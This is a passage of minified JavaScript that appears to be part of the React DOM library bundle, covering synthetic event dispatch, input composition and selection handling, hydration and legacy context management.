    deltaZ: 0,
    deltaMode: 0,
  }),
  Hp = De(Bp),
  Vp = [9, 13, 27, 32],
  Ni = xt && "CompositionEvent" in window,
  yr = null;
xt && "documentMode" in document && (yr = document.documentMode);
var Qp = xt && "TextEvent" in window && !yr,
  Tc = xt && (!Ni || (yr && 8 < yr && 11 >= yr)),
  Ds = " ",
  Os = !1;
function Lc(e, t) {
  switch (e) {
    case "keyup":
      return Vp.indexOf(t.keyCode) !== -1;
    case "keydown":
      return t.keyCode !== 229;
    case "keypress":
    case "mousedown":
    case "focusout":
      return !0;
    default:
      return !1;
  }
}
function jc(e) {
  return (e = e.detail), typeof e == "object" && "data" in e ? e.data : null;
}
var bn = !1;
function Kp(e, t) {
  switch (e) {
    case "compositionend":
      return jc(t);
    case "keypress":
      return t.which !== 32 ? null : ((Os = !0), Ds);
    case "textInput":
      return (e = t.data), e === Ds && Os ? null : e;
    default:
      return null;
  }
}
function Yp(e, t) {
  if (bn)
    return e === "compositionend" || (!Ni && Lc(e, t))
      ? ((e = Pc()), (El = ki = _t = null), (bn = !1), e)
      : null;
  switch (e) {
    case "paste":
      return null;
    case "keypress":
      if (!(t.ctrlKey || t.altKey || t.metaKey) || (t.ctrlKey && t.altKey)) {
        if (t.char && 1 < t.char.length) return t.char;
        if (t.which) return String.fromCharCode(t.which);
      }
      return null;
    case "compositionend":
      return Tc && t.locale !== "ko" ? null : t.data;
    default:
      return null;
  }
}
var Gp = {
  color: !0,
  date: !0,
  datetime: !0,
  "datetime-local": !0,
  email: !0,
  month: !0,
  number: !0,
  password: !0,
  range: !0,
  search: !0,
  tel: !0,
  text: !0,
  time: !0,
  url: !0,
  week: !0,
};
function zs(e) {
  var t = e && e.nodeName && e.nodeName.toLowerCase();
  return t === "input" ? !!Gp[e.type] : t === "textarea";
}
function $c(e, t, n, r) {
  sc(r),
    (t = Al(t, "onChange")),
    0 < t.length &&
      ((n = new Si("onChange", "change", null, n, r)),
      e.push({ event: n, listeners: t }));
}
var wr = null,
  _r = null;
function Xp(e) {
  Uc(e, 0);
}
function ua(e) {
  var t = En(e);
  if (tc(t)) return e;
}
function Zp(e, t) {
  if (e === "change") return t;
}
var _c = !1;
if (xt) {
  var Ia;
  if (xt) {
    var Ma = "oninput" in document;
    if (!Ma) {
      var As = document.createElement("div");
      As.setAttribute("oninput", "return;"),
        (Ma = typeof As.oninput == "function");
    }
    Ia = Ma;
  } else Ia = !1;
  _c = Ia && (!document.documentMode || 9 < document.documentMode);
}
function Ws() {
  wr && (wr.detachEvent("onpropertychange", Fc), (_r = wr = null));
}
function Fc(e) {
  if (e.propertyName === "value" && ua(_r)) {
    var t = [];
    $c(t, _r, e, gi(e)), fc(Xp, t);
  }
}
function Jp(e, t, n) {
  e === "focusin"
    ? (Ws(), (wr = t), (_r = n), wr.attachEvent("onpropertychange", Fc))
    : e === "focusout" && Ws();
}
function qp(e) {
  if (e === "selectionchange" || e === "keyup" || e === "keydown")
    return ua(_r);
}
function em(e, t) {
  if (e === "click") return ua(t);
}
function tm(e, t) {
  if (e === "input" || e === "change") return ua(t);
}
function nm(e, t) {
  return (e === t && (e !== 0 || 1 / e === 1 / t)) || (e !== e && t !== t);
}
var lt = typeof Object.is == "function" ? Object.is : nm;
function Fr(e, t) {
  if (lt(e, t)) return !0;
  if (typeof e != "object" || e === null || typeof t != "object" || t === null)
    return !1;
  var n = Object.keys(e),
    r = Object.keys(t);
  if (n.length !== r.length) return !1;
  for (r = 0; r < n.length; r++) {
    var l = n[r];
    if (!io.call(t, l) || !lt(e[l], t[l])) return !1;
  }
  return !0;
}
function Us(e) {
  for (; e && e.firstChild; ) e = e.firstChild;
  return e;
}
function Bs(e, t) {
  var n = Us(e);
  e = 0;
  for (var r; n; ) {
    if (n.nodeType === 3) {
      if (((r = e + n.textContent.length), e <= t && r >= t))
        return { node: n, offset: t - e };
      e = r;
    }
    e: {
      for (; n; ) {
        if (n.nextSibling) {
          n = n.nextSibling;
          break e;
        }
        n = n.parentNode;
      }
      n = void 0;
    }
    n = Us(n);
  }
}
function Rc(e, t) {
  return e && t
    ? e === t
      ? !0
      : e && e.nodeType === 3
      ? !1
      : t && t.nodeType === 3
      ? Rc(e, t.parentNode)
      : "contains" in e
      ? e.contains(t)
      : e.compareDocumentPosition
      ? !!(e.compareDocumentPosition(t) & 16)
      : !1
    : !1;
}
function Ic() {
  for (var e = window, t = Fl(); t instanceof e.HTMLIFrameElement; ) {
    try {
      var n = typeof t.contentWindow.location.href == "string";
    } catch {
      n = !1;
    }
    if (n) e = t.contentWindow;
    else break;
    t = Fl(e.document);
  }
  return t;
}
function Ci(e) {
  var t = e && e.nodeName && e.nodeName.toLowerCase();
  return (
    t &&
    ((t === "input" &&
      (e.type === "text" ||
        e.type === "search" ||
        e.type === "tel" ||
        e.type === "url" ||
        e.type === "password")) ||
      t === "textarea" ||
      e.contentEditable === "true")
  );
}
function rm(e) {
  var t = Ic(),
    n = e.focusedElem,
    r = e.selectionRange;
  if (
    t !== n &&
    n &&
    n.ownerDocument &&
    Rc(n.ownerDocument.documentElement, n)
  ) {
    if (r !== null && Ci(n)) {
      if (
        ((t = r.start),
        (e = r.end),
        e === void 0 && (e = t),
        "selectionStart" in n)
      )
        (n.selectionStart = t), (n.selectionEnd = Math.min(e, n.value.length));
      else if (
        ((e = ((t = n.ownerDocument || document) && t.defaultView) || window),
        e.getSelection)
      ) {
        e = e.getSelection();
        var l = n.textContent.length,
          a = Math.min(r.start, l);
        (r = r.end === void 0 ? a : Math.min(r.end, l)),
          !e.extend && a > r && ((l = r), (r = a), (a = l)),
          (l = Bs(n, a));
        var o = Bs(n, r);
        l &&
          o &&
          (e.rangeCount !== 1 ||
            e.anchorNode !== l.node ||
            e.anchorOffset !== l.offset ||
            e.focusNode !== o.node ||
            e.focusOffset !== o.offset) &&
          ((t = t.createRange()),
          t.setStart(l.node, l.offset),
          e.removeAllRanges(),
          a > r
            ? (e.addRange(t), e.extend(o.node, o.offset))
            : (t.setEnd(o.node, o.offset), e.addRange(t)));
      }
    }
    for (t = [], e = n; (e = e.parentNode); )
      e.nodeType === 1 &&
        t.push({ element: e, left: e.scrollLeft, top: e.scrollTop });
    for (typeof n.focus == "function" && n.focus(), n = 0; n < t.length; n++)
      (e = t[n]),
        (e.element.scrollLeft = e.left),
        (e.element.scrollTop = e.top);
  }
}
var lm = xt && "documentMode" in document && 11 >= document.documentMode,
  kn = null,
  Po = null,
  xr = null,
  To = !1;
function Hs(e, t, n) {
  var r = n.window === n ? n.document : n.nodeType === 9 ? n : n.ownerDocument;
  To ||
    kn == null ||
    kn !== Fl(r) ||
    ((r = kn),
    "selectionStart" in r && Ci(r)
      ? (r = { start: r.selectionStart, end: r.selectionEnd })
      : ((r = (
          (r.ownerDocument && r.ownerDocument.defaultView) ||
          window
        ).getSelection()),
        (r = {
          anchorNode: r.anchorNode,
          anchorOffset: r.anchorOffset,
          focusNode: r.focusNode,
          focusOffset: r.focusOffset,
        })),
    (xr && Fr(xr, r)) ||
      ((xr = r),
      (r = Al(Po, "onSelect")),
      0 < r.length &&
        ((t = new Si("onSelect", "select", null, t, n)),
        e.push({ event: t, listeners: r }),
        (t.target = kn))));
}
function cl(e, t) {
  var n = {};
  return (
    (n[e.toLowerCase()] = t.toLowerCase()),
    (n["Webkit" + e] = "webkit" + t),
    (n["Moz" + e] = "moz" + t),
    n
  );
}
var Sn = {
    animationend: cl("Animation", "AnimationEnd"),
    animationiteration: cl("Animation", "AnimationIteration"),
    animationstart: cl("Animation", "AnimationStart"),
    transitionend: cl("Transition", "TransitionEnd"),
  },
  Da = {},
  Mc = {};
xt &&
  ((Mc = document.createElement("div").style),
  "AnimationEvent" in window ||
    (delete Sn.animationend.animation,
    delete Sn.animationiteration.animation,
    delete Sn.animationstart.animation),
  "TransitionEvent" in window || delete Sn.transitionend.transition);
function ca(e) {
  if (Da[e]) return Da[e];
  if (!Sn[e]) return e;
  var t = Sn[e],
    n;
  for (n in t) if (t.hasOwnProperty(n) && n in Mc) return (Da[e] = t[n]);
  return e;
}
var Dc = ca("animationend"),
  Oc = ca("animationiteration"),
  zc = ca("animationstart"),
  Ac = ca("transitionend"),
  Wc = new Map(),
  Vs =
    "abort auxClick cancel canPlay canPlayThrough click close contextMenu copy cut drag dragEnd dragEnter dragExit dragLeave dragOver dragStart drop durationChange emptied encrypted ended error gotPointerCapture input invalid keyDown keyPress keyUp load loadedData loadedMetadata loadStart lostPointerCapture mouseDown mouseMove mouseOut mouseOver mouseUp paste pause play playing pointerCancel pointerDown pointerMove pointerOut pointerOver pointerUp progress rateChange reset resize seeked seeking stalled submit suspend timeUpdate touchCancel touchEnd touchStart volumeChange scroll toggle touchMove waiting wheel".split(
      " "
    );
function Qt(e, t) {
  Wc.set(e, t), hn(t, [e]);
}
for (var Oa = 0; Oa < Vs.length; Oa++) {
  var za = Vs[Oa],
    am = za.toLowerCase(),
    om = za[0].toUpperCase() + za.slice(1);
  Qt(am, "on" + om);
}
Qt(Dc, "onAnimationEnd");
Qt(Oc, "onAnimationIteration");
Qt(zc, "onAnimationStart");
Qt("dblclick", "onDoubleClick");
Qt("focusin", "onFocus");
Qt("focusout", "onBlur");
Qt(Ac, "onTransitionEnd");
zn("onMouseEnter", ["mouseout", "mouseover"]);
zn("onMouseLeave", ["mouseout", "mouseover"]);
zn("onPointerEnter", ["pointerout", "pointerover"]);
zn("onPointerLeave", ["pointerout", "pointerover"]);
hn(
  "onChange",
  "change click focusin focusout input keydown keyup selectionchange".split(" ")
);
hn(
  "onSelect",
  "focusout contextmenu dragend focusin keydown keyup mousedown mouseup selectionchange".split(
    " "
  )
);
hn("onBeforeInput", ["compositionend", "keypress", "textInput", "paste"]);
hn(
  "onCompositionEnd",
  "compositionend focusout keydown keypress keyup mousedown".split(" ")
);
hn(
  "onCompositionStart",
  "compositionstart focusout keydown keypress keyup mousedown".split(" ")
);
hn(
  "onCompositionUpdate",
  "compositionupdate focusout keydown keypress keyup mousedown".split(" ")
);
var mr =
    "abort canplay canplaythrough durationchange emptied encrypted ended error loadeddata loadedmetadata loadstart pause play playing progress ratechange resize seeked seeking stalled suspend timeupdate volumechange waiting".split(
      " "
    ),
  im = new Set("cancel close invalid load scroll toggle".split(" ").concat(mr));
function Qs(e, t, n) {
  var r = e.type || "unknown-event";
  (e.currentTarget = n), ap(r, t, void 0, e), (e.currentTarget = null);
}
function Uc(e, t) {
  t = (t & 4) !== 0;
  for (var n = 0; n < e.length; n++) {
    var r = e[n],
      l = r.event;
    r = r.listeners;
    e: {
      var a = void 0;
      if (t)
        for (var o = r.length - 1; 0 <= o; o--) {
          var i = r[o],
            s = i.instance,
            u = i.currentTarget;
          if (((i = i.listener), s !== a && l.isPropagationStopped())) break e;
          Qs(l, i, u), (a = s);
        }
      else
        for (o = 0; o < r.length; o++) {
          if (
            ((i = r[o]),
            (s = i.instance),
            (u = i.currentTarget),
            (i = i.listener),
            s !== a && l.isPropagationStopped())
          )
            break e;
          Qs(l, i, u), (a = s);
        }
    }
  }
  if (Il) throw ((e = So), (Il = !1), (So = null), e);
}
function V(e, t) {
  var n = t[Fo];
  n === void 0 && (n = t[Fo] = new Set());
  var r = e + "__bubble";
  n.has(r) || (Bc(t, e, 2, !1), n.add(r));
}
function Aa(e, t, n) {
  var r = 0;
  t && (r |= 4), Bc(n, e, r, t);
}
var dl = "_reactListening" + Math.random().toString(36).slice(2);
function Rr(e) {
  if (!e[dl]) {
    (e[dl] = !0),
      Xu.forEach(function (n) {
        n !== "selectionchange" && (im.has(n) || Aa(n, !1, e), Aa(n, !0, e));
      });
    var t = e.nodeType === 9 ? e : e.ownerDocument;
    t === null || t[dl] || ((t[dl] = !0), Aa("selectionchange", !1, t));
  }
}
function Bc(e, t, n, r) {
  switch (Cc(t)) {
    case 1:
      var l = bp;
      break;
    case 4:
      l = kp;
      break;
    default:
      l = bi;
  }
  (n = l.bind(null, t, n, e)),
    (l = void 0),
    !ko ||
      (t !== "touchstart" && t !== "touchmove" && t !== "wheel") ||
      (l = !0),
    r
      ? l !== void 0
        ? e.addEventListener(t, n, { capture: !0, passive: l })
        : e.addEventListener(t, n, !0)
      : l !== void 0
      ? e.addEventListener(t, n, { passive: l })
      : e.addEventListener(t, n, !1);
}
function Wa(e, t, n, r, l) {
  var a = r;
  if (!(t & 1) && !(t & 2) && r !== null)
    e: for (;;) {
      if (r === null) return;
      var o = r.tag;
      if (o === 3 || o === 4) {
        var i = r.stateNode.containerInfo;
        if (i === l || (i.nodeType === 8 && i.parentNode === l)) break;
        if (o === 4)
          for (o = r.return; o !== null; ) {
            var s = o.tag;
            if (
              (s === 3 || s === 4) &&
              ((s = o.stateNode.containerInfo),
              s === l || (s.nodeType === 8 && s.parentNode === l))
            )
              return;
            o = o.return;
          }
        for (; i !== null; ) {
          if (((o = tn(i)), o === null)) return;
          if (((s = o.tag), s === 5 || s === 6)) {
            r = a = o;
            continue e;
          }
          i = i.parentNode;
        }
      }
      r = r.return;
    }
  fc(function () {
    var u = a,
      d = gi(n),
      v = [];
    e: {
      var g = Wc.get(e);
      if (g !== void 0) {
        var y = Si,
          w = e;
        switch (e) {
          case "keypress":
            if (Nl(n) === 0) break e;
          case "keydown":
          case "keyup":
            y = Dp;
            break;
          case "focusin":
            (w = "focus"), (y = Ra);
            break;
          case "focusout":
            (w = "blur"), (y = Ra);
            break;
          case "beforeblur":
          case "afterblur":
            y = Ra;
            break;
          case "click":
            if (n.button === 2) break e;
          case "auxclick":
          case "dblclick":
          case "mousedown":
          case "mousemove":
          case "mouseup":
          case "mouseout":
          case "mouseover":
          case "contextmenu":
            y = Rs;
            break;
          case "drag":
          case "dragend":
          case "dragenter":
          case "dragexit":
          case "dragleave":
          case "dragover":
          case "dragstart":
          case "drop":
            y = Np;
            break;
          case "touchcancel":
          case "touchend":
          case "touchmove":
          case "touchstart":
            y = Ap;
            break;
          case Dc:
          case Oc:
          case zc:
            y = Tp;
            break;
          case Ac:
            y = Up;
            break;
          case "scroll":
            y = Sp;
            break;
          case "wheel":
            y = Hp;
            break;
          case "copy":
          case "cut":
          case "paste":
            y = jp;
            break;
          case "gotpointercapture":
          case "lostpointercapture":
          case "pointercancel":
          case "pointerdown":
          case "pointermove":
          case "pointerout":
          case "pointerover":
          case "pointerup":
            y = Ms;
        }
        var x = (t & 4) !== 0,
          k = !x && e === "scroll",
          m = x ? (g !== null ? g + "Capture" : null) : g;
        x = [];
        for (var c = u, h; c !== null; ) {
          h = c;
          var b = h.stateNode;
          if (
            (h.tag === 5 &&
              b !== null &&
              ((h = b),
              m !== null && ((b = Tr(c, m)), b != null && x.push(Ir(c, b, h)))),
            k)
          )
            break;
          c = c.return;
        }
        0 < x.length &&
          ((g = new y(g, w, null, n, d)), v.push({ event: g, listeners: x }));
      }
    }
    if (!(t & 7)) {
      e: {
        if (
          ((g = e === "mouseover" || e === "pointerover"),
          (y = e === "mouseout" || e === "pointerout"),
          g &&
            n !== xo &&
            (w = n.relatedTarget || n.fromElement) &&
            (tn(w) || w[bt]))
        )
          break e;
        if (
          (y || g) &&
          ((g =
            d.window === d
              ? d
              : (g = d.ownerDocument)
              ? g.defaultView || g.parentWindow
              : window),
          y
            ? ((w = n.relatedTarget || n.toElement),
              (y = u),
              (w = w ? tn(w) : null),
              w !== null &&
                ((k = vn(w)), w !== k || (w.tag !== 5 && w.tag !== 6)) &&
                (w = null))
            : ((y = null), (w = u)),
          y !== w)
        ) {
          if (
            ((x = Rs),
            (b = "onMouseLeave"),
            (m = "onMouseEnter"),
            (c = "mouse"),
            (e === "pointerout" || e === "pointerover") &&
              ((x = Ms),
              (b = "onPointerLeave"),
              (m = "onPointerEnter"),
              (c = "pointer")),
            (k = y == null ? g : En(y)),
            (h = w == null ? g : En(w)),
            (g = new x(b, c + "leave", y, n, d)),
            (g.target = k),
            (g.relatedTarget = h),
            (b = null),
            tn(d) === u &&
              ((x = new x(m, c + "enter", w, n, d)),
              (x.target = h),
              (x.relatedTarget = k),
              (b = x)),
            (k = b),
            y && w)
          )
            t: {
              for (x = y, m = w, c = 0, h = x; h; h = yn(h)) c++;
              for (h = 0, b = m; b; b = yn(b)) h++;
              for (; 0 < c - h; ) (x = yn(x)), c--;
              for (; 0 < h - c; ) (m = yn(m)), h--;
              for (; c--; ) {
                if (x === m || (m !== null && x === m.alternate)) break t;
                (x = yn(x)), (m = yn(m));
              }
              x = null;
            }
          else x = null;
          y !== null && Ks(v, g, y, x, !1),
            w !== null && k !== null && Ks(v, k, w, x, !0);
        }
      }
      e: {
        if (
          ((g = u ? En(u) : window),
          (y = g.nodeName && g.nodeName.toLowerCase()),
          y === "select" || (y === "input" && g.type === "file"))
        )
          var S = Zp;
        else if (zs(g))
          if (_c) S = tm;
          else {
            S = qp;
            var N = Jp;
          }
        else
          (y = g.nodeName) &&
            y.toLowerCase() === "input" &&
            (g.type === "checkbox" || g.type === "radio") &&
            (S = em);
        if (S && (S = S(e, u))) {
          $c(v, S, n, d);
          break e;
        }
        N && N(e, g, u),
          e === "focusout" &&
            (N = g._wrapperState) &&
            N.controlled &&
            g.type === "number" &&
            ho(g, "number", g.value);
      }
      switch (((N = u ? En(u) : window), e)) {
        case "focusin":
          (zs(N) || N.contentEditable === "true") &&
            ((kn = N), (Po = u), (xr = null));
          break;
        case "focusout":
          xr = Po = kn = null;
          break;
        case "mousedown":
          To = !0;
          break;
        case "contextmenu":
        case "mouseup":
        case "dragend":
          (To = !1), Hs(v, n, d);
          break;
        case "selectionchange":
          if (lm) break;
        case "keydown":
        case "keyup":
          Hs(v, n, d);
      }
      var P;
      if (Ni)
        e: {
          switch (e) {
            case "compositionstart":
              var C = "onCompositionStart";
              break e;
            case "compositionend":
              C = "onCompositionEnd";
              break e;
            case "compositionupdate":
              C = "onCompositionUpdate";
              break e;
          }
          C = void 0;
        }
      else
        bn
          ? Lc(e, n) && (C = "onCompositionEnd")
          : e === "keydown" && n.keyCode === 229 && (C = "onCompositionStart");
      C &&
        (Tc &&
          n.locale !== "ko" &&
          (bn || C !== "onCompositionStart"
            ? C === "onCompositionEnd" && bn && (P = Pc())
            : ((_t = d),
              (ki = "value" in _t ? _t.value : _t.textContent),
              (bn = !0))),
        (N = Al(u, C)),
        0 < N.length &&
          ((C = new Is(C, e, null, n, d)),
          v.push({ event: C, listeners: N }),
          P ? (C.data = P) : ((P = jc(n)), P !== null && (C.data = P)))),
        (P = Qp ? Kp(e, n) : Yp(e, n)) &&
          ((u = Al(u, "onBeforeInput")),
          0 < u.length &&
            ((d = new Is("onBeforeInput", "beforeinput", null, n, d)),
            v.push({ event: d, listeners: u }),
            (d.data = P)));
    }
    Uc(v, t);
  });
}
function Ir(e, t, n) {
  return { instance: e, listener: t, currentTarget: n };
}
function Al(e, t) {
  for (var n = t + "Capture", r = []; e !== null; ) {
    var l = e,
      a = l.stateNode;
    l.tag === 5 &&
      a !== null &&
      ((l = a),
      (a = Tr(e, n)),
      a != null && r.unshift(Ir(e, a, l)),
      (a = Tr(e, t)),
      a != null && r.push(Ir(e, a, l))),
      (e = e.return);
  }
  return r;
}
function yn(e) {
  if (e === null) return null;
  do e = e.return;
  while (e && e.tag !== 5);
  return e || null;
}
function Ks(e, t, n, r, l) {
  for (var a = t._reactName, o = []; n !== null && n !== r; ) {
    var i = n,
      s = i.alternate,
      u = i.stateNode;
    if (s !== null && s === r) break;
    i.tag === 5 &&
      u !== null &&
      ((i = u),
      l
        ? ((s = Tr(n, a)), s != null && o.unshift(Ir(n, s, i)))
        : l || ((s = Tr(n, a)), s != null && o.push(Ir(n, s, i)))),
      (n = n.return);
  }
  o.length !== 0 && e.push({ event: t, listeners: o });
}
var sm = /\r\n?/g,
  um = /\u0000|\uFFFD/g;
function Ys(e) {
  return (typeof e == "string" ? e : "" + e)
    .replace(
      sm,
      `
`
    )
    .replace(um, "");
}
function fl(e, t, n) {
  if (((t = Ys(t)), Ys(e) !== t && n)) throw Error(E(425));
}
function Wl() {}
var Lo = null,
  jo = null;
function $o(e, t) {
  return (
    e === "textarea" ||
    e === "noscript" ||
    typeof t.children == "string" ||
    typeof t.children == "number" ||
    (typeof t.dangerouslySetInnerHTML == "object" &&
      t.dangerouslySetInnerHTML !== null &&
      t.dangerouslySetInnerHTML.__html != null)
  );
}
var _o = typeof setTimeout == "function" ? setTimeout : void 0,
  cm = typeof clearTimeout == "function" ? clearTimeout : void 0,
  Gs = typeof Promise == "function" ? Promise : void 0,
  dm =
    typeof queueMicrotask == "function"
      ? queueMicrotask
      : typeof Gs < "u"
      ? function (e) {
          return Gs.resolve(null).then(e).catch(fm);
        }
      : _o;
function fm(e) {
  setTimeout(function () {
    throw e;
  });
}
function Ua(e, t) {
  var n = t,
    r = 0;
  do {
    var l = n.nextSibling;
    if ((e.removeChild(n), l && l.nodeType === 8))
      if (((n = l.data), n === "/$")) {
        if (r === 0) {
          e.removeChild(l), $r(t);
          return;
        }
        r--;
      } else (n !== "$" && n !== "$?" && n !== "$!") || r++;
    n = l;
  } while (n);
  $r(t);
}
function Ot(e) {
  for (; e != null; e = e.nextSibling) {
    var t = e.nodeType;
    if (t === 1 || t === 3) break;
    if (t === 8) {
      if (((t = e.data), t === "$" || t === "$!" || t === "$?")) break;
      if (t === "/$") return null;
    }
  }
  return e;
}
function Xs(e) {
  e = e.previousSibling;
  for (var t = 0; e; ) {
    if (e.nodeType === 8) {
      var n = e.data;
      if (n === "$" || n === "$!" || n === "$?") {
        if (t === 0) return e;
        t--;
      } else n === "/$" && t++;
    }
    e = e.previousSibling;
  }
  return null;
}
var Gn = Math.random().toString(36).slice(2),
  st = "__reactFiber$" + Gn,
  Mr = "__reactProps$" + Gn,
  bt = "__reactContainer$" + Gn,
  Fo = "__reactEvents$" + Gn,
  pm = "__reactListeners$" + Gn,
  mm = "__reactHandles$" + Gn;
function tn(e) {
  var t = e[st];
  if (t) return t;
  for (var n = e.parentNode; n; ) {
    if ((t = n[bt] || n[st])) {
      if (
        ((n = t.alternate),
        t.child !== null || (n !== null && n.child !== null))
      )
        for (e = Xs(e); e !== null; ) {
          if ((n = e[st])) return n;
          e = Xs(e);
        }
      return t;
    }
    (e = n), (n = e.parentNode);
  }
  return null;
}
function Yr(e) {
  return (
    (e = e[st] || e[bt]),
    !e || (e.tag !== 5 && e.tag !== 6 && e.tag !== 13 && e.tag !== 3) ? null : e
  );
}
function En(e) {
  if (e.tag === 5 || e.tag === 6) return e.stateNode;
  throw Error(E(33));
}
function da(e) {
  return e[Mr] || null;
}
var Ro = [],
  Nn = -1;
function Kt(e) {
  return { current: e };
}
function Q(e) {
  0 > Nn || ((e.current = Ro[Nn]), (Ro[Nn] = null), Nn--);
}
function B(e, t) {
  Nn++, (Ro[Nn] = e.current), (e.current = t);
}
var Vt = {},
  xe = Kt(Vt),
  Pe = Kt(!1),
  cn = Vt;
function An(e, t) {
  var n = e.type.contextTypes;
  if (!n) return Vt;
  var r = e.stateNode;
  if (r && r.__reactInternalMemoizedUnmaskedChildContext === t)
    return r.__reactInternalMemoizedMaskedChildContext;
  var l = {},
    a;
  for (a in n) l[a] = t[a];
  return (
    r &&
      ((e = e.stateNode),
      (e.__reactInternalMemoizedUnmaskedChildContext = t),
      (e.__reactInternalMemoizedMaskedChildContext = l)),
    l
  );
}
function Te(e) {
  return (e = e.childContextTypes), e != null;
}
function Ul() {
  Q(Pe), Q(xe);
}
function Zs(e, t, n) {
  if (xe.current !== Vt) throw Error(E(168));
  B(xe, t), B(Pe, n);
}
function Hc(e, t, n) {
  var r = e.stateNode;
  if (((t = t.childContextTypes), typeof r.getChildContext != "function"))
    return n;
  r = r.getChildContext();
  for (var l in r) if (!(l in t)) throw Error(E(108, Jf(e) || "Unknown", l));
  return J({}, n, r);
}
function Bl(e) {
  return (
    (e =
      ((e = e.stateNode) && e.__reactInternalMemoizedMergedChildContext) || Vt),
    (cn = xe.current),
    B(xe, e),
    B(Pe, Pe.current),
    !0
  );
}
function Js(e, t, n) {
  var r = e.stateNode;
  if (!r) throw Error(E(169));
  n
    ? ((e = Hc(e, t, cn)),
      (r.__reactInternalMemoizedMergedChildContext = e),
      Q(Pe),
      Q(xe),
      B(xe, e))
    : Q(Pe),
    B(Pe, n);
}
var ht = null,
  fa = !1,
  Ba = !1;
function Vc(e) {
  ht === null ? (ht = [e]) : ht.push(e);
}
function hm(e) {
  (fa = !0), Vc(e);
}
function Yt() {
  if (!Ba && ht !== null) {
    Ba = !0;
    var e = 0,
      t = z;
    try {
      var n = ht;
      for (z = 1; e < n.length; e++) {
        var r = n[e];
        do r = r(!0);
        while (r !== null);
      }
      (ht = null), (fa = !1);
    } catch (l) {
      throw (ht !== null && (ht = ht.slice(e + 1)), vc(yi, Yt), l);
    } finally {
      (z = t), (Ba = !1);
    }
  }
  return null;
}
var Cn = [],
  Pn = 0,
  Hl = null,
  Vl = 0,
  Ae = [],
  We = 0,
  dn = null,
  vt = 1,
  gt = "";
function Jt(e, t) {
  (Cn[Pn++] = Vl), (Cn[Pn++] = Hl), (Hl = e), (Vl = t);
}
function Qc(e, t, n) {
  (Ae[We++] = vt), (Ae[We++] = gt), (Ae[We++] = dn), (dn = e);
  var r = vt;
  e = gt;
  var l = 32 - nt(r) - 1;
  (r &= ~(1 << l)), (n += 1);
  var a = 32 - nt(t) + l;
  if (30 < a) {
    var o = l - (l % 5);
    (a = (r & ((1 << o) - 1)).toString(32)),
      (r >>= o),
      (l -= o),
      (vt = (1 << (32 - nt(t) + l)) | (n << l) | r),
      (gt = a + e);
  } else (vt = (1 << a) | (n << l) | r), (gt = e);
}
function Pi(e) {
  e.return !== null && (Jt(e, 1), Qc(e, 1, 0));
}
function Ti(e) {
  for (; e === Hl; )
    (Hl = Cn[--Pn]), (Cn[Pn] = null), (Vl = Cn[--Pn]), (Cn[Pn] = null);
  for (; e === dn; )
    (dn = Ae[--We]),
      (Ae[We] = null),
      (gt = Ae[--We]),
      (Ae[We] = null),
      (vt = Ae[--We]),
      (Ae[We] = null);
}
var Fe = null,
  _e = null,
  Y = !1,
  qe = null;
function Kc(e, t) {
  var n = Ue(5, null, null, 0);
  (n.elementType = "DELETED"),
    (n.stateNode = t),
    (n.return = e),
    (t = e.deletions),
    t === null ? ((e.deletions = [n]), (e.flags |= 16)) : t.push(n);
}
function qs(e, t) {
  switch (e.tag) {
    case 5:
      var n = e.type;
      return (
        (t =
          t.nodeType !== 1 || n.toLowerCase() !== t.nodeName.toLowerCase()
            ? null
            : t),
        t !== null
          ? ((e.stateNode = t), (Fe = e), (_e = Ot(t.firstChild)), !0)
          : !1
      );
    case 6:
      return (
        (t = e.pendingProps === "" || t.nodeType !== 3 ? null : t),
        t !== null ? ((e.stateNode = t), (Fe = e), (_e = null), !0) : !1
      );
    case 13:
      return (
        (t = t.nodeType !== 8 ? null : t),
        t !== null
          ? ((n = dn !== null ? { id: vt, overflow: gt } : null),
            (e.memoizedState = {
              dehydrated: t,
              treeContext: n,
              retryLane: 1073741824,
            }),
            (n = Ue(18, null, null, 0)),
            (n.stateNode = t),
            (n.return = e),
            (e.child = n),
            (Fe = e),
            (_e = null),
            !0)
          : !1
      );
    default:
      return !1;
  }
}
function Io(e) {
  return (e.mode & 1) !== 0 && (e.flags & 128) === 0;
}
function Mo(e) {
  if (Y) {
    var t = _e;
    if (t) {
      var n = t;
      if (!qs(e, t)) {
        if (Io(e)) throw Error(E(418));
        t = Ot(n.nextSibling);
        var r = Fe;
        t && qs(e, t)
          ? Kc(r, n)
          : ((e.flags = (e.flags & -4097) | 2), (Y = !1), (Fe = e));
      }
    } else {
      if (Io(e)) throw Error(E(418));
      (e.flags = (e.flags & -4097) | 2), (Y = !1), (Fe = e);
    }
  }
}
function eu(e) {
  for (e = e.return; e !== null && e.tag !== 5 && e.tag !== 3 && e.tag !== 13; )
    e = e.return;
  Fe = e;
}
function pl(e) {
  if (e !== Fe) return !1;
  if (!Y) return eu(e), (Y = !0), !1;
  var t;
  if (
    ((t = e.tag !== 3) &&
      !(t = e.tag !== 5) &&
      ((t = e.type),
      (t = t !== "head" && t !== "body" && !$o(e.type, e.memoizedProps))),
    t && (t = _e))
  ) {
    if (Io(e)) throw (Yc(), Error(E(418)));
    for (; t; ) Kc(e, t), (t = Ot(t.nextSibling));
  }
  if ((eu(e), e.tag === 13)) {
    if (((e = e.memoizedState), (e = e !== null ? e.dehydrated : null), !e))
      throw Error(E(317));
    e: {
      for (e = e.nextSibling, t = 0; e; ) {
        if (e.nodeType === 8) {
          var n = e.data;
          if (n === "/$") {
            if (t === 0) {
              _e = Ot(e.nextSibling);
              break e;
            }
            t--;
          } else (n !== "$" && n !== "$!" && n !== "$?") || t++;
        }
        e = e.nextSibling;
      }
      _e = null;
    }
  } else _e = Fe ? Ot(e.stateNode.nextSibling) : null;
  return !0;
}
function Yc() {
  for (var e = _e; e; ) e = Ot(e.nextSibling);
}
function Wn() {
  (_e = Fe = null), (Y = !1);
}
function Li(e) {
  qe === null ? (qe = [e]) : qe.push(e);
}
var vm = Et.ReactCurrentBatchConfig;
function Ze(e, t) {
  if (e && e.defaultProps) {
    (t = J({}, t)), (e = e.defaultProps);
    for (var n in e) t[n] === void 0 && (t[n] = e[n]);
    return t;
  }
  return t;
}
var Ql = Kt(null),
  Kl = null,
  Tn = null,
  ji = null;
function $i() {
  ji = Tn = Kl = null;
}
function _i(e) {
  var t = Ql.current;
  Q(Ql), (e._currentValue = t);
}
function Do(e, t, n) {
  for (; e !== null; ) {
    var r = e.alternate;
    if (
      ((e.childLanes & t) !== t
        ? ((e.childLanes |= t), r !== null && (r.childLanes |= t))
        : r !== null && (r.childLanes & t) !== t && (r.childLanes |= t),
      e === n)
    )
      break;
    e = e.return;
